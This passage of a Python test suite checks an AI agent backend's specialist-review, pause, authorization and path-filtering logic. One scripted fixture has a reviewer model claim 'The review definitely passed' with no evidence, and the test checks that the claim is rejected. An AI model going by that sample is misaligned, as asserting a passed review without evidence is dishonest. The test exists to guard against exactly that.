        ),
    )
    try:
        replayed = restored.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert [
            event.subagent
            for event in replayed
            if isinstance(event, BackendSubagentEvent)
            and event.subagent.status
            in {BackendSubagentStatus.COMPLETED, BackendSubagentStatus.ERROR}
        ] == terminal
        assert empty.call_count == 0
        assert authorizations == ([("review-0", "review-1")] if scoped else [])
        assert calls == 2
        restored_usage = (
            restored._get_conversation().conversation_stats.get_combined_metrics().get_snapshot()
        )
        assert restored_usage.accumulated_token_usage == usage.accumulated_token_usage
        assert restored_usage.accumulated_cost == usage.accumulated_cost
    finally:
        restored.close()


@pytest.mark.parametrize("decision", ["reject", "revoked"])
def test_scoped_review_denial_never_starts_a_child(tmp_path: Path, decision: str) -> None:
    messages = [
        _task_message(
            f"denied-{index}",
            description="Review evidence",
            prompt="Review the supplied synthetic evidence.",
            specialist_id=reviewer,
        )
        for index, reviewer in enumerate(("data-quality-reviewer", "statistical-reviewer"))
    ]
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[],
                tool_calls=[call for message in messages for call in message.tool_calls or []],
            )
        ]
    )
    checks: list[tuple[str, ...]] = []

    def authorize(actions: Sequence[ActionEvent]) -> ParallelReviewPlan | None:
        checks.append(tuple(action.tool_call_id for action in actions))
        raise ValueError("The scoped review authorization expired")

    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="denied-parallel-review",
        specialist_catalog=_specialist_catalog(),
        review_batch_authorizer=authorize,
        env={},
        conversation_factory=_conversation_factory(
            tmp_path, llm, tools=[_specialist_tool(structured_reviews=True)]
        ),
    )
    try:
        backend._register_specialized_agents()
        backend.submit_turn(session_id="session-1", prompt="Review synthetic evidence")
        group = _wait_for_pending_group(backend)
        assert len(group.actions) == 2
        assert checks == []
        backend.resolve_confirmation(
            session_id="session-1", action_group_id=group.group_id, approved=decision == "revoked"
        )
        if decision == "revoked":
            _wait_for_lifecycle(backend, BackendLifecycle.ERROR)
        assert checks == ([("denied-0", "denied-1")] if decision == "revoked" else [])
        assert llm.call_count == 1
        events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert not any(
            isinstance(event, BackendSubagentEvent)
            and event.subagent.status
            in {BackendSubagentStatus.RUNNING, BackendSubagentStatus.COMPLETED}
            for event in events
        )
    finally:
        backend.close()


@pytest.mark.parametrize("task_count", [2, 3])
@pytest.mark.parametrize("scoped", [False, True])
def test_parent_pause_interrupts_both_native_specialist_model_calls(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    task_count: int,
    scoped: bool,
    parallel_review_plan: ParallelReviewPlan,
) -> None:
    started = 0
    stopped = 0
    lock = Lock()
    both_started = Event()
    both_stopped = Event()
    complete = TestLLM.acompletion
    reviewers = ("data-quality-reviewer", "statistical-reviewer", "reproducibility-reviewer")[
        :task_count
    ]
    plan = parallel_review_plan.model_copy(
        update={"scope": parallel_review_plan.scope.model_copy(update={"reviewer_ids": reviewers})}
    )

    async def wait_for_interrupt(
        llm: TestLLM,
        messages: list[Message],
        tools: Sequence[ToolDefinition[Action, Observation]] | None = None,
        add_security_risk_prediction: bool = False,
        on_token: AnyTokenCallbackType | None = None,
        call_context: LLMCallContext | None = None,
        **kwargs: object,
    ) -> LLMResponse:
        nonlocal started, stopped
        if any(tool.name == "task" for tool in tools or []):
            return await complete(
                llm,
                messages=messages,
                tools=tools,
                add_security_risk_prediction=add_security_risk_prediction,
                on_token=on_token,
                call_context=call_context,
                **kwargs,
            )
        with lock:
            started += 1
            if started == 2:
                both_started.set()
        try:
            await asyncio.sleep(30)
            raise AssertionError("Specialist model request was not cancelled")
        finally:
            with lock:
                stopped += 1
                if stopped == 2:
                    both_stopped.set()

    monkeypatch.setattr(TestLLM, "acompletion", wait_for_interrupt)
    messages = [
        _task_message(
            f"pause-{index}",
            description="Review evidence",
            prompt="Synthetic review",
            specialist_id=reviewer,
        )
        for index, reviewer in enumerate(reviewers)
    ]
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[],
                tool_calls=[call for message in messages for call in (message.tool_calls or [])],
            ),
        ]
    )
    conversation_id = uuid.uuid4()
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="parallel-interrupt",
        specialist_catalog=_specialist_catalog(),
        review_batch_authorizer=(lambda _: plan) if scoped else None,
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool(structured_reviews=True)],
            tool_concurrency_limit=1 if scoped else 2,
            conversation_id=conversation_id,
        ),
    )
    try:
        backend._register_specialized_agents()
        backend.submit_turn(session_id="session-1", prompt="Review the synthetic evidence.")
        group = _wait_for_pending_group(backend)
        backend.resolve_confirmation(
            session_id="session-1", action_group_id=group.group_id, approved=True
        )
        assert both_started.wait(5)
        events = backend.pause(session_id="session-1")
        assert both_stopped.wait(5)
        assert not backend._run_active()
        state = cast(LocalConversation, backend._get_conversation()).state
        assert state.execution_status == ConversationExecutionStatus.PAUSED
        # The parent stopped before recording a result for its in-flight tasks.
        interrupted = {
            event.action_id
            for event in state.active_branch()
            if isinstance(event, AgentErrorEvent) and event.recovery_reason == "interrupted"
        }
        assert len(interrupted) >= 2
        assert interrupted <= {action.action_id for action in group.actions}
        assert {
            event.action_id
            for event in events
            if isinstance(event, BackendErrorEvent)
            and event.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
            and event.action_id is not None
        } == interrupted
        assert any(
            isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.ERROR
            for event in events
        )
        assert llm.call_count == 1
        assert started == stopped == 2
    finally:
        backend.close()
    empty = TestLLM.from_messages([])
    restored = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="parallel-interrupt",
        specialist_catalog=_specialist_catalog(),
        review_batch_authorizer=(lambda _: plan) if scoped else None,
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            empty,
            tools=[_specialist_tool(structured_reviews=True)],
            tool_concurrency_limit=1 if scoped else 2,
            conversation_id=conversation_id,
        ),
    )
    try:
        replayed = restored.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert {
            event.action_id
            for event in replayed
            if isinstance(event, BackendErrorEvent)
            and event.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
            and event.action_id is not None
        } == interrupted
        assert restored.resume(session_id="session-1") == (
            BackendErrorEvent(error_code=BackendErrorCode.ACTION_OUTCOME_UNKNOWN),
        )
        assert empty.call_count == 0
        assert started == stopped == 2
    finally:
        restored.close()


@pytest.mark.parametrize(
    ("input_limit", "condenser_limit", "diagnostic"),
    [
        (16_384, 2048, "HW-AGENT-014"),
        (None, None, "HW-AGENT-011"),
    ],
)
def test_specialist_refuses_a_fixed_prompt_without_a_sufficient_budget(
    tmp_path: Path, input_limit: int | None, condenser_limit: int | None, diagnostic: str
) -> None:
    from openhands.sdk.context.condenser import default_condenser

    from heartwood.gateway._specialist_task import _InterruptibleSpecialistConversation

    llm = TestLLM.from_messages(
        [_assistant_message("The child must not make a model request.")],
        max_input_tokens=input_limit,
    )
    condenser = default_condenser(llm).model_copy(update={"max_tokens": condenser_limit})
    child = _InterruptibleSpecialistConversation(
        agent=Agent(llm=llm, tools=[], condenser=condenser),
        workspace=tmp_path,
        visualizer=None,
    )
    try:
        cast(BaseConversation, child).send_message("Review the synthetic evidence.")
        with pytest.raises(ValueError, match=diagnostic):
            asyncio.run(child.arun())
        assert llm.call_count == 0
    finally:
        child.close()


@pytest.mark.parametrize("during_initialization", [False, True])
def test_prepared_specialist_does_not_restart_after_parent_pause(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, during_initialization: bool
) -> None:
    from openhands.sdk.conversation.cancellation import CancellationToken

    from heartwood.gateway._specialist_task import _InterruptibleSpecialistConversation

    llm = TestLLM.from_messages([_assistant_message("This cancelled child must not run.")])
    child = _InterruptibleSpecialistConversation(
        agent=Agent(llm=llm, tools=[]),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        profile_store_dir=tmp_path / "profiles",
        visualizer=None,
    )
    token = CancellationToken()
    child._parent_cancel_token = token
    try:
        cast(BaseConversation, child).send_message("Review only the supplied synthetic evidence.")
        if during_initialization:
            started = Event()
            release = Event()

            def initialize() -> None:
                started.set()
                assert release.wait(5)

            monkeypatch.setattr(child, "_ensure_agent_ready", initialize)

            async def cancel_initialization() -> None:
                task = asyncio.create_task(child.arun())
                try:
                    assert await asyncio.to_thread(started.wait, 2)
                    token.cancel()
                    child.interrupt()
                    await asyncio.wait_for(task, timeout=2)
                finally:
                    release.set()

            asyncio.run(cancel_initialization())
        else:
            token.cancel()
            child.interrupt()
            child.run()
        assert llm.call_count == 0
        assert child.state.execution_status == ConversationExecutionStatus.PAUSED
        assert child._arun_task is None
    finally:
        child.close()


def test_structured_specialist_plain_prose_cannot_replace_review_proposals(tmp_path: Path) -> None:
    llm = TestLLM.from_messages(
        [
            _task_message(
                "review-call",
                description="Review analysis",
                prompt="Review supplied source",
                specialist_id="cohort-feature-reviewer",
            ),
            _assistant_message("The review definitely passed. No structured evidence is provided."),
            _assistant_message("The specialist failed to supply its required review."),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="missing-review",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool(structured_reviews=True)],
        ),
    )
    backend._register_specialized_agents()
    try:
        backend.submit_turn(session_id="session-1", prompt="Review analysis")
        group = _wait_for_pending_group(backend)
        backend.resolve_confirmation(
            session_id="session-1", action_group_id=group.group_id, approved=True
        )
        events = _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
        reviews = [event.subagent for event in events if isinstance(event, BackendSubagentEvent)]
        assert any(item.status == BackendSubagentStatus.ERROR for item in reviews)
        assert all(item.review_proposals is None for item in reviews)
        assert "review definitely passed" not in repr(events)
    finally:
        backend.close()


def test_translation_reports_analyzed_risk_and_nonzero_exit() -> None:
    action = _terminal_action_event("action-1", "call-1", "false")
    tool_call = _tool_call(action, analyzed_risk="medium")
    observation = ObservationEvent(
        id="observation-1",
        tool_name="terminal",
        tool_call_id="call-1",
        action_id=action.id,
        observation=TerminalObservation(command="false", exit_code=127),
    )
    translated = _tool_observation(
        observation,
        source_event_id="openhands:observation-1",
    )

    assert tool_call.risk == "medium"
    assert _analyzed_risk(cast(SecurityAnalyzerBase, _FailingAnalyzer()), action) == "high"
    assert isinstance(translated, BackendToolExecutionEvent)
    assert translated.tool_execution.tool_call_id == action.id
    assert translated.tool_execution.action_id == "action-1"
    assert translated.tool_execution.exit_code == 127
    assert translated.tool_execution.summary == "terminal failed"


def test_typed_action_evidence_uses_openhands_ids_and_only_structured_file_paths(
    tmp_path: Path,
) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    file_arguments = {
        "command": "create",
        "path": str(workspace / "results" / "summary.py"),
        "file_text": "answer = 42\n",
    }
    file_action = _terminal_action_event(
        "action-file",
        "call-file",
        "placeholder",
    ).model_copy(
        update={
            "tool_name": "file_editor",
            "tool_call": MessageToolCall(
                id="call-file",
                name="file_editor",
                arguments=json.dumps(file_arguments),
                origin="completion",
            ),
            "action": FileEditorAction(
                command="create",
                path=str(workspace / "results" / "summary.py"),
                file_text="answer = 42\n",
            ),
        }
    )
    view_action = file_action.model_copy(
        update={
            "id": "action-view",
            "tool_call_id": "call-view",
            "tool_call": file_action.tool_call.model_copy(update={"id": "call-view"}),
            "action": FileEditorAction(
                command="view",
                path=str(workspace / "results" / "summary.py"),
            ),
        }
    )
    escaping_action = file_action.model_copy(
        update={
            "id": "action-escape",
            "tool_call_id": "call-escape",
            "tool_call": file_action.tool_call.model_copy(update={"id": "call-escape"}),
            "action": FileEditorAction(
                command="create",
                path=str(tmp_path / "outside.py"),
                file_text="outside = True\n",
            ),
        }
    )

    file_call = _tool_call(file_action, workspace=workspace)
    view_call = _tool_call(view_action, workspace=workspace)
    escaping_call = _tool_call(escaping_action, workspace=workspace)
    terminal_call = _tool_call(
        _terminal_action_event("action-terminal", "call-terminal", "touch not-evidence.txt"),
        workspace=workspace,
    )
    task_call = _tool_call(_subagent_action_event(), workspace=workspace)

    assert file_call.action_id == "action-file"
    assert file_call.tool_call_id == "action-file"
    assert file_call.kind == "file-editor"
    assert file_call.affected_paths == ("results/summary.py",)
    assert file_call.project_path == "results/summary.py"
    assert view_call.affected_paths == ()
    assert view_call.project_path == "results/summary.py"
    assert escaping_call.affected_paths == ()
    assert escaping_call.project_path is None
    assert terminal_call.kind == "terminal"
    assert terminal_call.affected_paths == ()
    assert terminal_call.project_path is None
    assert task_call.kind == "task"
    assert task_call.summary == "Plan analysis"


@pytest.mark.parametrize(
    "private_path",
    [
        "results/.HeArTwOoD/private.txt",
        "results/.GiT/config",
    ],
)
def test_typed_action_evidence_excludes_case_variant_private_paths(
    tmp_path: Path,
    private_path: str,
) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    absolute_path = workspace / private_path
    arguments = {
        "command": "create",
        "path": str(absolute_path),
        "file_text": "private\n",
    }
    action = _terminal_action_event(
        "action-private",
        "call-private",
        "placeholder",
    ).model_copy(
        update={
            "tool_name": "file_editor",
            "tool_call": MessageToolCall(
                id="call-private",
                name="file_editor",
                arguments=json.dumps(arguments),
                origin="completion",
            ),
            "action": FileEditorAction(
                command="create",
                path=str(absolute_path),
                file_text="private\n",
            ),
        }
    )

    tool_call = _tool_call(action, workspace=workspace)

    assert tool_call.project_path is None
    assert tool_call.affected_paths == ()


def test_tool_result_is_bounded_before_private_session_persistence() -> None:
    output = "head-sentinel\n" + ("result\n" * 5_000) + "tail-sentinel\n"
    observation = ObservationEvent(
        id="observation-1",
        tool_name="terminal",
        tool_call_id="call-1",
        action_id="action-1",
        observation=TerminalObservation.from_text(
            output,
            command="python analysis.py",
            exit_code=0,
        ),
    )

    translated = _tool_observation(
        observation,
        source_event_id="openhands:observation-1",
    )

    assert isinstance(translated, BackendToolExecutionEvent)
    assert translated.tool_execution.result is not None
    assert len(translated.tool_execution.result) <= 16_000
    assert len(translated.tool_execution.result.splitlines()) <= 240
    assert translated.tool_execution.result.startswith("head-sentinel\n")
    assert translated.tool_execution.result.endswith("tail-sentinel\n")
    assert "Heartwood output truncated" in translated.tool_execution.result
    assert translated.tool_execution.result_truncated is True


def test_tool_result_preserves_bounded_text_exactly() -> None:
    observation = ObservationEvent(
        id="observation-1",
        tool_name="terminal",
        tool_call_id="call-1",
        action_id="action-1",
        observation=TerminalObservation.from_text(
            "first\r\nsecond\n",
            command="python analysis.py",
            exit_code=0,
        ),
    )

    translated = _tool_observation(
        observation,
        source_event_id="openhands:observation-1",
    )

    assert isinstance(translated, BackendToolExecutionEvent)
    assert translated.tool_execution.result == "first\r\nsecond\n"
    assert translated.tool_execution.result_truncated is False


def test_openhands_backend_preflights_credential_reference(tmp_path: Path) -> None:
    backend = OpenHandsSdkBackend(
        profile=_remote_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="credential-test",
        env={},
        conversation_factory=_finished_conversation_factory(
            tmp_path,
            TestLLM.from_messages([]),
        ),
    )

    assert backend.configuration_error == "active model profile credential reference is unavailable"


@pytest.mark.parametrize(
    ("model", "endpoint"),
    [
        ("openai/gpt-5.4", "https://api.openai.com/v1/chat/completions"),
        ("openai/gpt-4.1", "https://api.openai.com/v1/responses"),
    ],
)
def test_openhands_backend_rejects_stale_provider_routes(
    tmp_path: Path,
    model: str,
    endpoint: str,
) -> None:
    backend = OpenHandsSdkBackend(
        profile=ModelProfile(
            profile_id="openai",
            model=model,
            policy_endpoint=endpoint,
            credential_kind="environment",
            api_key_env="OPENAI_API_KEY",
        ),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="route-test",
        env={"OPENAI_API_KEY": "test-key"},
        conversation_factory=_finished_conversation_factory(
            tmp_path,
            TestLLM.from_messages([]),
        ),
    )

    assert backend.configuration_error == (
        "The active model profile request path does not match OpenHands"
    )


def test_openhands_finish_events_map_only_to_a_final_agent_message(
    tmp_path: Path,
) -> None:
    action, observation = _finish_event_pair()
    backend = _backend(
        tmp_path,
        _finished_conversation_factory(tmp_path, TestLLM.from_messages([])),
    )

    translated_action = backend._translate_event(action, session_id="session-1")
    translated_observation = backend._translate_event(
        observation,
        session_id="session-1",
    )

    assert translated_action == (
        BackendAgentMessageEvent(
            message="The requested file was created.",
            source_event_id=f"openhands:{action.id}:message",
        ),
    )
    assert translated_observation == ()


def test_openhands_finish_events_persist_without_tool_or_audit_activity(
    tmp_path: Path,
) -> None:
    action, observation = _finish_event_pair()
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    state.execution_status = ConversationExecutionStatus.FINISHED
    state.events = (action, observation)
    conversation.state = state
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    service = SessionService.local_default(
        tmp_path / "sessions",
        session_id="session-1",
        backend=backend,
        env={},
        clock=lambda: "2026-07-25T00:00:00Z",
    )
    try:
        service.reconcile()
        service.handle(
            SessionCommand(
                command_id="audit",
                session_id="session-1",
                kind=CommandKind.AUDIT_EXPORT,
                actor_id="test-user",
                created_at="2026-07-25T00:00:00Z",
            )
        )

        replayed = service.replay_events()
        assert [
            event.payload["content"]
            for event in replayed
            if event.kind == EventKind.AGENT_MESSAGE_EMITTED
        ] == ["The requested file was created."]
        assert all(
            event.kind not in {EventKind.TOOL_CALL_PROPOSED, EventKind.TOOL_EXECUTION_RECORDED}
            for event in replayed
        )
        audit_events = [
            json.loads(line) for line in service.store.read_audit_export().splitlines() if line
        ]
        assert all(event.get("payload", {}).get("tool_name") != "finish" for event in audit_events)
    finally:
        service.close()


def _backend(
    tmp_path: Path,
    factory: ConversationFactory,
) -> OpenHandsSdkBackend:
    return OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="backend-test",
        env={},
        conversation_factory=factory,
    )


def _finish_event_pair() -> tuple[ActionEvent, ObservationEvent]:
    action = ActionEvent(
        id="finish-action",
        thought=[],
        action=FinishAction(message="The requested file was created."),
        tool_name=FinishTool.name,
        tool_call_id="finish-call",
        tool_call=MessageToolCall(
            id="finish-call",
            name=FinishTool.name,
            arguments='{"message":"The requested file was created."}',
            origin="completion",
        ),
        llm_response_id="finish-response",
        security_risk=SecurityRisk.LOW,
        summary="Report completion",
    )
    return (
        action,
        ObservationEvent(
            id="finish-observation",
            tool_name=FinishTool.name,
            tool_call_id="finish-call",
            observation=FinishObservation(),
            action_id=action.id,
        ),
    )


def _conversation_factory(
    tmp_path: Path,
    llm: TestLLM,
    *,
    tools: list[Tool],
    conversation_id: uuid.UUID | None = None,
    persistence_dir: Path | None = None,
    workspace: Path | None = None,
    skills: list[Skill] | None = None,
    tool_concurrency_limit: int = 1,
) -> ConversationFactory:
    if llm.max_input_tokens is None:
        llm.max_input_tokens = 32_768

    def factory(
        callback: Callable[[OpenHandsEvent], None],
        token_callback: Callable[[LLMStreamChunk], None],
    ) -> BaseConversation:
        resolved_persistence_dir = persistence_dir or tmp_path / "openhands"
        resolved_conversation_id = conversation_id or uuid.uuid4()
        settings = OpenHandsAgentSettings(
            llm=llm,
            tools=tools,
            agent_context=_agent_context([] if skills is None else skills),
            enable_classify_and_switch_llm_tool=False,
            tool_concurrency_limit=tool_concurrency_limit,
        )
        conversation = LocalConversation(
            agent=settings.create_agent(),
            workspace=workspace or tmp_path / "workspace",
            persistence_dir=resolved_persistence_dir,
            conversation_id=resolved_conversation_id,
            profile_store_dir=resolved_persistence_dir / "profiles",
            file_store=ContentMinimizedLocalFileStore(
                LocalConversation.get_persistence_dir(
                    resolved_persistence_dir,
                    resolved_conversation_id,
                )
            ),
            callbacks=[callback],
            token_callbacks=[token_callback],
            visualizer=None,
            delete_on_close=False,
        )
        conversation.set_confirmation_policy(AlwaysConfirm())
        return conversation

    return factory


def _finished_conversation_factory(
    tmp_path: Path,
    llm: TestLLM,
) -> ConversationFactory:
    return _conversation_factory(tmp_path, llm, tools=[])


def _openhands_gateway(
    project_root: Path,
    llm: TestLLM,
    *,
    conversation_id: uuid.UUID,
) -> SessionGateway:
    def service_factory(sessions_root: Path, session_id: str) -> SessionService:
        backend = OpenHandsSdkBackend(
            profile=_local_profile(),
            workspace=project_root,
            persistence_dir=sessions_root / session_id / "openhands",
            conversation_key=f"{project_root}#{session_id}",
            env={},
            conversation_factory=_conversation_factory(
                project_root,
                llm,
                tools=[Tool(name=TerminalTool.name)],
                conversation_id=conversation_id,
                persistence_dir=sessions_root / session_id / "openhands",
                workspace=project_root,
            ),
        )
        return SessionService.local_default(
            sessions_root,
            session_id=session_id,
            backend=backend,
            env={},
            clock=lambda: "2026-07-25T00:00:00Z",
        )

    return SessionGateway(
        project=ProjectContext(project_root),
        service_factory=service_factory,
        env={},
        backend_id="openhands-sdk",
    )


def _wait_for_gateway_pending_approval(
    gateway: SessionGateway,
) -> SessionProjection:
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        projection = gateway.session_projection(session_id="session-1")
        if projection.pending_approval is not None:
            return projection
        time.sleep(0.02)
    pytest.fail("gateway did not expose the OpenHands confirmation group")


def _wait_for_gateway_lifecycle(
    gateway: SessionGateway,
    lifecycle: str,
) -> None:
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        projection = gateway.session_projection(session_id="session-1")
        if projection.lifecycle.status == lifecycle:
            return
        time.sleep(0.02)
    pytest.fail(f"gateway did not reach {lifecycle}")


def _durable_projection(projection: SessionProjection) -> dict[str, JsonValue]:
    payload = projection.model_dump(mode="json", by_alias=True)
    payload.pop("streamEpoch")
    payload.pop("streamRevision")
    return cast(dict[str, JsonValue], payload)


def _wait_for_lifecycle(
    backend: OpenHandsSdkBackend,
    lifecycle: BackendLifecycle,
) -> tuple[BackendEvent, ...]:
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        events = backend.reconcile(
            session_id="session-1",
            known_source_event_ids=frozenset(),
        )
        if any(
            isinstance(event, BackendLifecycleEvent) and event.lifecycle == lifecycle
            for event in events
        ):
            return events
        time.sleep(0.02)
    pytest.fail(f"OpenHands did not reach {lifecycle}")


def _wait_for_pending_group(backend: OpenHandsSdkBackend) -> PendingActionGroup:
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        group = backend.pending_action_group(session_id="session-1")
        if group is not None:
            return group
        time.sleep(0.02)
    pytest.fail("OpenHands did not request confirmation")


def _assistant_message(text: str) -> Message:
    return Message(role="assistant", content=[TextContent(text=text)])


def _tool_message(*calls: tuple[str, str]) -> Message:
    return Message(
        role="assistant",
        content=[TextContent(text="")],
        tool_calls=[
            MessageToolCall(
                id=tool_call_id,
                name="terminal",
                arguments=json.dumps({"command": command}),
                origin="completion",
            )
            for tool_call_id, command in calls
        ],
    )


class _StrictToolHistoryTestLLM(TestLLM):
    """Reject tool results that do not retain their preceding tool call."""

    def completion(
        self,
        messages: list[Message],
        tools: Sequence[ToolDefinition[Action, Observation]] | None = None,
        add_security_risk_prediction: bool = False,
        on_token: TokenCallbackType | None = None,
        call_context: LLMCallContext | None = None,
        **kwargs: object,
    ) -> LLMResponse:
        seen_tool_calls: set[str] = set()
        for message in messages:
            if message.tool_calls:
                seen_tool_calls.update(call.id for call in message.tool_calls)
            if message.role == "tool":
                assert message.tool_call_id in seen_tool_calls
        return super().completion(
            messages=messages,
            tools=tools,
            add_security_risk_prediction=add_security_risk_prediction,
            on_token=on_token,
            call_context=call_context,
            **kwargs,
        )


def _terminal_action_event(
    event_id: str,
    tool_call_id: str,
    command: str,
) -> ActionEvent:
    return ActionEvent(
        id=event_id,
        thought=[],
        action=TerminalAction(command=command),
        tool_name="terminal",
        tool_call_id=tool_call_id,
        tool_call=MessageToolCall(
            id=tool_call_id,
            name="terminal",
            arguments=json.dumps({"command": command}),
            origin="completion",
        ),
        llm_response_id=f"response-{event_id}",
        security_risk=SecurityRisk.LOW,
        summary="Run a bounded command",
    )


def _subagent_action_event() -> ActionEvent:
    return ActionEvent(
        id="subagent-action",
        thought=[],
        action=TaskAction(
            description="Plan analysis",
            prompt="Plan a synthetic analysis",
            subagent_type="research-planner",
        ),
        tool_name="task",
        tool_call_id="subagent-call",
        tool_call=MessageToolCall(
            id="subagent-call",
            name="task",
            arguments=(
                '{"description":"Plan analysis","prompt":"Plan a synthetic analysis",'
                '"subagent_type":"research-planner"}'
            ),
            origin="completion",
        ),
        llm_response_id="response-subagent",
        security_risk=SecurityRisk.LOW,
        summary="Delegate analysis planning",
    )


def _task_message(
    call_id: str,
    *,
    description: str,
    prompt: str,
    specialist_id: str,
    resume: str | None = None,
) -> Message:
    arguments: dict[str, str] = {
        "description": description,
        "prompt": prompt,
        "subagent_type": specialist_id,
    }
    if resume is not None:
        arguments["resume"] = resume
    return Message(
        role="assistant",
        content=[TextContent(text="")],
        tool_calls=[
            MessageToolCall(
                id=call_id,
                name="task",
                arguments=json.dumps(arguments, sort_keys=True),
                origin="completion",
            )
        ],
    )


def _local_profile(
    *,
    max_input_tokens: int | None = None,
    max_output_tokens: int | None = None,
) -> ModelProfile:
    return ModelProfile(
        profile_id="heartwood",
        model="openai/local-model",
        base_url="http://127.0.0.1:8765/v1",
        policy_endpoint="http://127.0.0.1:8765/v1/chat/completions",
        credential_kind="none",
        max_input_tokens=max_input_tokens,
        max_output_tokens=max_output_tokens,
    )


def _remote_profile() -> ModelProfile:
    return ModelProfile(
        profile_id="remote",
        model="openai/remote",
        policy_endpoint="https://api.openai.com/v1/chat/completions",
        credential_kind="environment",
        api_key_env="OPENAI_API_KEY",
    )


def _repository_root() -> Path:
    return Path(__file__).resolve().parents[3]


def _verified_skills_root() -> Path:
    return _repository_root() / "vendor" / "heartwood-skills" / "skills"


@cache
def _specialist_catalog() -> SpecialistCatalog:
    return load_specialist_catalog(
        _repository_root() / "agents" / "verified",
        _verified_skills_root(),
    )


def _specialist_result(summary: str, structured: bool) -> Message:
    if not structured:
        return _assistant_message(summary)
    return Message(
        role="assistant",
        content=[],
        tool_calls=[
            MessageToolCall(
                id="review-finish",
                name="finish",
                origin="completion",
                arguments=json.dumps(
                    {
                        "message": summary,
                        "candidates": [
                            {
                                "candidate_id": "syntax-1",
                                "condition": "python-source-invalid",
                                "category": "coding",
                                "severity": "high",
                                "summary": "The supplied synthetic source is incomplete.",
                                "artifact_ids": ["program"],
                            }
                        ],
                    }
                ),
            )
        ],
    )


def _specialist_tool(*, structured_reviews: bool = False) -> Tool:
    return Tool(
        name=HeartwoodSpecialistToolSet.name,
        params={
            "specialists": [
                {
                    "specialist_id": role.specialist_id,
                    "label": role.label,
                    "description": role.definition.description,
                }
                for role in _specialist_catalog().available_roles
            ],
            "structured_reviews": structured_reviews,
        },
    )


class _FailingAnalyzer:
    def security_risk(self, action: ActionEvent) -> object:  # noqa: ARG002
        raise RuntimeError("synthetic analyzer failure")


class _ControlledConversation:
    def __init__(self) -> None:
        self.id = uuid.uuid4()
        self.started = Event()
        self.release = Event()
        self.stopped = Event()
        self.messages: list[tuple[str, str | None]] = []
        self.closed = False
        self.interrupted = False
        self.pause_calls = 0
        self.state = _ControlledState(self.id)

    def send_message(self, message: str, sender: str | None = None) -> None:
        self.messages.append((message, sender))

    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        self.started.set()
        while not self.release.wait(timeout=0.01):
            pass
        self.state.execution_status = (
            ConversationExecutionStatus.PAUSED
            if self.interrupted
            else ConversationExecutionStatus.FINISHED
        )
        self.stopped.set()

    def interrupt(self) -> None:
        self.interrupted = True
        self.state.execution_status = ConversationExecutionStatus.PAUSED
        self.release.set()

    def pause(self) -> None:
        self.pause_calls += 1
        self.state.execution_status = ConversationExecutionStatus.PAUSED

    def reject_pending_actions(self, reason: str) -> None:  # noqa: ARG002
        self.state.execution_status = ConversationExecutionStatus.FINISHED

    def close(self) -> None:
        self.closed = True


class _DelayedInterruptConversation(_ControlledConversation):
    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        self.started.set()
        while not self.release.is_set():
            await asyncio.sleep(0.01)
        await asyncio.sleep(0.05)
        self.state.execution_status = ConversationExecutionStatus.PAUSED
        self.stopped.set()

    def interrupt(self) -> None:
        self.interrupted = True
        self.release.set()


class _ControlledState:
    def __init__(self, conversation_id: uuid.UUID) -> None:
        self.id = conversation_id
        self.execution_status = ConversationExecutionStatus.IDLE
        self.agent = SimpleNamespace(llm=None, condenser=None)
        self.view = SimpleNamespace(events=())
        self.stats: ConversationStats | SimpleNamespace = SimpleNamespace(
            usage_to_metrics={},
            get_combined_metrics=lambda: SimpleNamespace(
                get_snapshot=lambda: SimpleNamespace(accumulated_token_usage=None)
            ),
        )

    def active_branch(self) -> Sequence[OpenHandsEvent]:
        return ()

    def rebuild_view(self) -> None:
        self.view.events = tuple(self.active_branch())


class _BranchState(_ControlledState):
    def __init__(self, conversation_id: uuid.UUID) -> None:
        super().__init__(conversation_id)
        self.events: tuple[OpenHandsEvent, ...] = ()

    def active_branch(self) -> Sequence[OpenHandsEvent]:
        return self.events


class _PendingState(_ControlledState):
    def __init__(self, conversation_id: uuid.UUID, action: ActionEvent) -> None:
        super().__init__(conversation_id)
